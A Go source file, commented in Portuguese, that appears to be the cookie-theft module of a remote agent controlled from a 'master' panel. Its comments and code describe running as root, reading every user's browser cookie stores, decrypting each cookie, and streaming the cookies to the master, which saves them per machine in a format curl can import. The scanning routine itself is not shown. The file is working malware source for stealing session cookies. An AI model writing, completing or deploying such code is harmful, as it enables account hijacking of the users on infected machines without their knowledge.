// language: Go, file: agent/internal/cookie/cookie.go
// Sessão `cookies`: varre os bancos de cookies dos navegadores instalados na
// máquina e devolve cada cookie decifrado ao master, em frames JSON de uma
// linha. O master grava a lista em ~/P1E/<maquina>/cookies.txt (formato
// Netscape, importável por curl/yt-dlp) e transmite o progresso no terminal
// do painel. Roda como root: lê os perfis de todos os usuários.
package cookie

import (
	"encoding/json"
	"fmt"
	"sync"
	"time"
)

// Cookie é um registro normalizado, independente do navegador de origem.
type Cookie struct {
	Browser  string `json:"browser"`
	Profile  string `json:"profile"`
	Domain   string `json:"domain"`
	Path     string `json:"path"`
	Name     string `json:"name"`
	Value    string `json:"value"`
	Secure   bool   `json:"secure"`
	HTTPOnly bool   `json:"http_only"`
	Expires  int64  `json:"expires,omitempty"` // unix; 0 = cookie de sessão
	HostOnly bool   `json:"host_only"`
	Source   string `json:"source"` // arquivo de origem
}

// Msg é o envelope de uma linha enviada ao master.
type Msg struct {
	Type     string  `json:"type"` // log | cookie | done | error
	Level    string  `json:"level,omitempty"`
	Text     string  `json:"text,omitempty"`
	Cookie   *Cookie `json:"cookie,omitempty"`
	Total    int     `json:"total,omitempty"`
	Profiles int     `json:"profiles,omitempty"`
	Files    int     `json:"files,omitempty"`
}

type Handler struct {
	mu   sync.Mutex
	send func([]byte) error

	stop chan struct{}
	once sync.Once
	done chan struct{}
}

func New() *Handler {
	return &Handler{
		stop: make(chan struct{}),
		done: make(chan struct{}),
	}
}

func (h *Handler) Done() <-chan struct{} { return h.done }

func (h *Handler) Start(send func([]byte) error) error {
	h.mu.Lock()
	h.send = send
	h.mu.Unlock()
	go h.run()
	return nil
}

// OnData aceita {"cmd":"stop"} para abortar uma varredura longa.
func (h *Handler) OnData(b []byte) {
	var req struct {
		Cmd string `json:"cmd"`
	}
	if json.Unmarshal(b, &req) == nil && req.Cmd == "stop" {
		h.Close()
	}
}

func (h *Handler) Close() {
	h.once.Do(func() { close(h.stop) })
}

func (h *Handler) sendMsg(m Msg) {
	b, err := json.Marshal(m)
	if err != nil {
		return
	}
	b = append(b, '\n')
	h.mu.Lock()
	send := h.send
	h.mu.Unlock()
	if send != nil {
		_ = send(b)
	}
}

func (h *Handler) logf(level, format string, args ...any) {
	h.sendMsg(Msg{Type: "log", Level: level, Text: fmt.Sprintf(format, args...)})
}

func (h *Handler) emitCookie(c Cookie) {
	h.sendMsg(Msg{Type: "cookie", Cookie: &c})
}

func (h *Handler) run() {
	defer h.once.Do(func() { close(h.done) })
	h.logf("info", "varredura de cookies iniciada")
	profiles, files, total, err := scan(h.stop, h.logf, h.emitCookie)
	if err != nil {
		h.logf("erro", "%v", err)
		h.sendMsg(Msg{Type: "error", Text: err.Error()})
		return
	}
	h.sendMsg(Msg{Type: "done", Total: total, Profiles: profiles, Files: files})
	h.logf("ok", "fim: %d cookies em %d perfis (%d arquivos)", total, profiles, files)
	// pequeno respiro antes de fechar a sessão: garante que os frames finais
	// sejam drenados pelo master antes do "close".
	select {
	case <-time.After(250 * time.Millisecond):
	case <-h.stop:
	}
}
